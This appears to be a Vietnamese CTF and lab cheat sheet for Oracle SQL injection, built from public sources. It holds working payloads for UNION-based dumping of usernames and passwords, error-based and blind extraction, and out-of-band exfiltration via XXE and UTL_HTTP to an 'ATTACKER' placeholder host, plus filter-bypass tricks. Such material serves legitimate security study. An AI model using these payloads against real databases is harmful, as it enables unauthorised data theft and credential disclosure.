# Oracle

Oracle hiếm gặp trong CTF Web vì nặng và cài đặt phức tạp, nhưng lại xuất hiện khá nhiều trong các lab luyện tập (nhiều lab SQL injection của PortSwigger dùng Oracle). Đặc điểm dễ nhận ra nhất: mọi câu `SELECT` đều phải có `FROM`, nên bạn sẽ viết `FROM dual` liên tục.

> **Chưa chạy thử.** Các payload trong trang được đối chiếu từ PayloadsAllTheThings và SQL injection cheat sheet của PortSwigger, nhưng chưa chạy trên máy chủ thật. Nếu bạn phát hiện chỗ nào sai, hãy góp ý nhé.

## Mục lục

- [Thông tin chung](#thông-tin-chung)
- [Liệt kê bảng và cột](#liệt-kê-bảng-và-cột)
- [UNION mẫu](#union-mẫu)
- [Lấy dòng thứ n](#lấy-dòng-thứ-n)
- [Error-based](#error-based)
- [Blind](#blind)
- [Out-of-band](#out-of-band)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Bẫy hay gặp](#bẫy-hay-gặp)

## Thông tin chung

| Mục đích | Cú pháp |
|---|---|
| Comment | `--`, `/* ... */` (không có `#`) |
| Phiên bản | `SELECT banner FROM v$version`, `SELECT version FROM v$instance` |
| Người dùng | `SELECT user FROM dual` |
| Tên cơ sở dữ liệu | `SELECT ora_database_name FROM dual`, `SELECT global_name FROM global_name` |
| Bảng giả | `dual` (một dòng, một cột), dùng khi bạn chỉ muốn tính một biểu thức |
| Nối chuỗi | `'a'\|\|'b'`, `CONCAT('a','b')` (chỉ nhận đúng 2 tham số) |
| Cắt chuỗi, mã ký tự | `SUBSTR(s,2,1)`, `ASCII('a')`, `CHR(97)` |
| Độ dài | `LENGTH(s)` |
| Lấy một dòng | `WHERE ROWNUM=1`, `FETCH FIRST 1 ROWS ONLY` (từ bản 12c) |
| Gộp nhiều dòng | `LISTAGG(cot, ',') WITHIN GROUP (ORDER BY cot)` |

## Liệt kê bảng và cột

```sql
SELECT LISTAGG(owner||'.'||table_name, ',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner NOT IN ('SYS','SYSTEM')
SELECT LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name) FROM user_tables
SELECT LISTAGG(column_name, ',') WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name='USERS'
```

Oracle lưu tên bảng, tên cột bằng **chữ hoa**. Viết `table_name='users'` sẽ không ra gì cả, phải là `'USERS'`.

`all_tables` có rất nhiều bảng hệ thống. Lọc theo `owner` như dòng đầu, hoặc chỉ xem bảng của người dùng hiện tại qua `user_tables`.

## UNION mẫu

```text
x' UNION SELECT NULL,NULL FROM dual--
x' UNION SELECT banner,NULL FROM v$version--
x' UNION SELECT username||':'||password,NULL FROM users--
```

Như PostgreSQL, Oracle kiểm tra kiểu dữ liệu chặt, nên hãy bắt đầu bằng `NULL`.

## Lấy dòng thứ n

Đây là chỗ nhiều bạn mắc kẹt. `WHERE ROWNUM=2` **luôn rỗng**, vì `ROWNUM` được đánh số lúc dòng được chọn: dòng đầu tiên mang `ROWNUM=1`, không thoả `=2` nên bị loại; dòng kế tiếp lại trở thành dòng số 1, và cứ thế không dòng nào được chọn. Cách đúng:

```sql
SELECT username FROM (SELECT username, ROWNUM r FROM users) WHERE r=2
SELECT username FROM users OFFSET 1 ROWS FETCH NEXT 1 ROWS ONLY          -- từ bản 12c
```

## Error-based

Khác PostgreSQL, ép chuỗi sang số trong Oracle chỉ báo `ORA-01722: invalid number`, **không kèm giá trị**. Bạn phải dùng các hàm có sẵn mà thông báo lỗi chứa tham số đầu vào:

```text
x' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))--
x' AND 1=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||(SELECT user FROM dual)||'~')--
x' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT user FROM dual))--
```

| Hàm | Dữ liệu hiện trong lỗi | Điều kiện |
|---|---|---|
| `CTXSYS.DRITHSX.SN` | `DRG-11701: thesaurus [dữ liệu] does not exist` | Cần thành phần Oracle Text |
| `DBMS_UTILITY.SQLID_TO_SQLHASH` | Lỗi "SQL Id không hợp lệ" kèm chuỗi bạn đưa vào | Hai dấu `~` giúp bạn thấy rõ dữ liệu bắt đầu và kết thúc ở đâu |
| `UTL_INADDR.GET_HOST_NAME` | `ORA-29257: host [dữ liệu] unknown` | Từ bản 11g cần quyền mạng (ACL) |

Thử lần lượt, hàm nào chạy được trên server thì dùng hàm đó.

## Blind

**Kiểu đúng/sai:**

```text
Ao thun' AND ASCII(SUBSTR((SELECT user FROM dual),1,1))>69--
```

**Lỗi có điều kiện** (lỗi `ORA-01476: divisor is equal to zero` khi điều kiện đúng):

```text
x'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

Kiểu chèn `'||(...)||'` rất đáng nhớ: bạn **không cần comment**, phần đuôi câu truy vấn vẫn hợp lệ, và giá trị ban đầu chỉ bị nối thêm một chuỗi rỗng. Kiểu này dùng được cho cả PostgreSQL và SQLite.

**Thời gian** (cần quyền dùng gói `DBMS_PIPE`):

```text
x'||(SELECT CASE WHEN (1=1) THEN 'a'||dbms_pipe.receive_message(('a'),2) ELSE NULL END FROM dual)||'
```

`dbms_pipe.receive_message(('a'),2)` chờ tin nhắn trên ống tên `a` trong 2 giây. Không ai gửi gì nên nó chờ đủ 2 giây rồi trả về.

## Out-of-band

Trên Oracle chưa vá, hàm `xmltype` xử lý thực thể XML ngoài (XXE), nên bạn bắt được server gửi request ra ngoài:

```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://ATTACKER/"> %remote;]>'),'/l') FROM dual
```

Mang dữ liệu theo tên miền:

```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT user FROM dual)||'.ATTACKER/"> %remote;]>'),'/l') FROM dual
```

Khi gửi trong URL, nhớ mã hoá `%` thành `%25` và `;` thành `%3b`, nếu không payload bị hỏng trước khi tới được cơ sở dữ liệu.

Các cách khác, cần quyền mạng từ bản 11g:

```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.ATTACKER') FROM dual
SELECT UTL_HTTP.REQUEST('http://ATTACKER/'||(SELECT user FROM dual)) FROM dual
```

## Vượt bộ lọc

| Bị chặn | Thay bằng |
|---|---|
| Dấu nháy | `CHR(97)\|\|CHR(100)\|\|CHR(109)\|\|CHR(105)\|\|CHR(110)` (là `admin`) |
| Dấu cách | `/**/`, xuống dòng `%0a`, tab `%09` |
| Dấu bằng | `LIKE`, `IN`, `BETWEEN` |
| Comment | Chèn kiểu `'\|\|(...)\|\|'`, không cần comment |

## Bẫy hay gặp

- Mọi câu `SELECT` phải có `FROM`. Thiếu `FROM dual` là lỗi ngay.
- **Chuỗi rỗng chính là `NULL`.** `'' IS NULL` là đúng, nên điều kiện kiểu `WHERE x = ''` không bao giờ đúng.
- Tên bảng, tên cột lưu bằng chữ hoa.
- `WHERE ROWNUM=2` luôn rỗng, xem [Lấy dòng thứ n](#lấy-dòng-thứ-n).
- Dấu nháy kép bao tên định danh, không phải chuỗi: `"admin"` là tên cột `admin`, không phải chữ `admin`.
- Không có stacked queries.
- Đọc tệp hay chạy lệnh trong Oracle cần quyền rất cao (Java, `DBMS_SCHEDULER`, `UTL_FILE`) và hiếm gặp trong CTF Web, nên trang này không đi sâu.
